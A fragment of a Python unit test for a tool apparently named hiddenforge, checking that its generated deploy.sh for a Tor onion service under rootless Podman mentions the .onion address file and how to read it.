    """3.0 writes <name>.onion under rootless Podman too; deploy.sh names it as the
    host-readable copy and prints the command that reads the address meanwhile."""
    rc = hf.main(["setup", "--runtime", "podman", "--backend", "web:80", "--name", "app",
                  "-o", str(tmp_path), "--json"])
    assert rc == 0
    capsys.readouterr()
    script = (tmp_path / "deploy.sh").read_text()
    assert "/$svc.onion, written once the service is reachable" in script
    assert "$svc/hostname belongs to the tor user" in script
    assert "hiddenforge show --container tor" in script
